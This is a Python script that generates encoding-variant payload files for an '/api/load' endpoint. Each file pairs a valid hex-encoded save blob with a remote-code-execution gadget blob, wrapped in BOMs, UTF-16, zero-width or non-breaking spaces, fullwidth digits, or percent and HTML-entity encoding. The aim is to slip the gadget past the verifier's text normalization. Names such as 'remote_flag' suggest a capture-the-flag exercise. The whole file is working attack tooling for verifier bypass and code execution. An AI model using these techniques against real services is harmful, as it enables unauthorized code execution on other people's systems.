#!/usr/bin/env python3
"""Build Unicode/text-normalization outer-body payloads for /api/load."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import sys
import time
import urllib.parse
from pathlib import Path

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "text-outer-normalization-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def latest(path_glob: str) -> Path:
    paths = sorted(HERE.glob(path_glob))
    if not paths:
        raise SystemExit(f"no files match {path_glob}")
    return paths[-1]


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def hex_save(b64_part: bytes | str, digest: str) -> bytes:
    if isinstance(b64_part, str):
        b64_part = b64_part.encode("ascii")
    return binascii.hexlify(b64_part + digest.encode("ascii"))


def fullwidth_hex(hex_bytes: bytes) -> bytes:
    table = {**{ord(str(i)): chr(0xFF10 + i) for i in range(10)}, **{ord(c): chr(0xFF41 + i) for i, c in enumerate("abcdef")}}
    return hex_bytes.decode("ascii").translate(table).encode("utf-8")


def every(hex_bytes: bytes, sep: bytes, n: int = 32) -> bytes:
    chunks = [hex_bytes[i : i + n] for i in range(0, len(hex_bytes), n)]
    return sep.join(chunks)


def add(records: list[dict], payload_dir: Path, label: str, body: bytes, variant: str) -> None:
    dst = payload_dir / safe(f"{len(records):03d}_{label}.bak")
    dst.write_bytes(body)
    records.append(
        {
            "label": label,
            "selected_file": str(dst.relative_to(HERE)),
            "loader_target": "rce_text_outer_normalization",
            "rce_variant": variant,
            "verifier_decoder": "outer_text_normalizer",
            "loader_decoder": "outer_text_normalizer",
            "body_len": len(body),
            "body_sha256": hashlib.sha256(body).hexdigest(),
        }
    )


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_hex = hex_save(sample["b64"], sample["digest"])
    rce_dir = latest("rce-gadget-output/*/remote_flag").parent / "remote_flag"
    summary_path = rce_dir.parent / "summary.json"
    nonce = ""
    if summary_path.exists():
        nonce = json.loads(summary_path.read_text(encoding="utf-8")).get("nonce", "")

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    records: list[dict] = []

    for b64_path in sorted(rce_dir.glob("*.b64.txt")):
        variant = b64_path.name.replace(".b64.txt", "")
        rce_hex = hex_save(b64_path.read_bytes().strip(), sample["digest"])
        joined = valid_hex + b"\n" + rce_hex
        reverse_joined = rce_hex + b"\n" + valid_hex
        for label, body in [
            ("utf8_bom_valid_lf_rce", b"\xef\xbb\xbf" + joined),
            ("utf8_bom_rce_lf_valid", b"\xef\xbb\xbf" + reverse_joined),
            ("utf16le_bom_valid_lf_rce", b"\xff\xfe" + joined.decode("ascii").encode("utf-16le")),
            ("utf16le_bom_rce_lf_valid", b"\xff\xfe" + reverse_joined.decode("ascii").encode("utf-16le")),
            ("utf16be_bom_valid_lf_rce", b"\xfe\xff" + joined.decode("ascii").encode("utf-16be")),
            ("utf16be_bom_rce_lf_valid", b"\xfe\xff" + reverse_joined.decode("ascii").encode("utf-16be")),
            ("nul_interleave_valid_lf_rce", joined.decode("ascii").encode("utf-16le")),
            ("nul_interleave_rce_lf_valid", reverse_joined.decode("ascii").encode("utf-16le")),
            ("zero_width_every32_valid_lf_rce", every(valid_hex, "\u200b".encode("utf-8")) + b"\n" + every(rce_hex, "\u200b".encode("utf-8"))),
            ("zero_width_every32_rce_lf_valid", every(rce_hex, "\u200b".encode("utf-8")) + b"\n" + every(valid_hex, "\u200b".encode("utf-8"))),
            ("nbsp_every32_valid_lf_rce", every(valid_hex, "\u00a0".encode("utf-8")) + b"\n" + every(rce_hex, "\u00a0".encode("utf-8"))),
            ("fullwidth_valid_lf_rce", fullwidth_hex(valid_hex) + b"\n" + fullwidth_hex(rce_hex)),
            ("fullwidth_rce_lf_valid", fullwidth_hex(rce_hex) + b"\n" + fullwidth_hex(valid_hex)),
            ("percent_valid_lf_rce", urllib.parse.quote_from_bytes(valid_hex).encode("ascii") + b"%0a" + urllib.parse.quote_from_bytes(rce_hex).encode("ascii")),
            ("percent_rce_lf_valid", urllib.parse.quote_from_bytes(rce_hex).encode("ascii") + b"%0a" + urllib.parse.quote_from_bytes(valid_hex).encode("ascii")),
            ("form_percent_valid_rce", b"save=" + urllib.parse.quote_from_bytes(valid_hex).encode("ascii") + b"&alt=" + urllib.parse.quote_from_bytes(rce_hex).encode("ascii")),
            ("form_percent_rce_valid", b"save=" + urllib.parse.quote_from_bytes(rce_hex).encode("ascii") + b"&alt=" + urllib.parse.quote_from_bytes(valid_hex).encode("ascii")),
            ("html_entity_valid_lf_rce", b"".join(f"&#x{c:02x};".encode("ascii") for c in valid_hex) + b"\n" + b"".join(f"&#x{c:02x};".encode("ascii") for c in rce_hex)),
        ]:
            add(records, payload_dir, f"{label}_{variant}", body, variant)

    manifest = {
        "sample": 5,
        "nonce": nonce,
        "source_rce_dir": str(rce_dir.relative_to(HERE)),
        "selected_count": len(records),
        "selected": records,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2), encoding="utf-8")
    lines = [
        "# text_outer_normalization_payloads",
        "",
        f"nonce: `{nonce}`",
        f"source_rce_dir: `{rce_dir.relative_to(HERE)}`",
        f"selected_count: {len(records)}",
        "",
    ]
    for rec in records[:80]:
        lines.append(f"- variant=`{rec['rce_variant']}` file=`{rec['selected_file']}`")
    (out_dir / "manifest.md").write_text("\n".join(lines) + "\n", encoding="utf-8")
    print("\n".join(lines))
    return 0 if records else 1


if __name__ == "__main__":
    raise SystemExit(main())
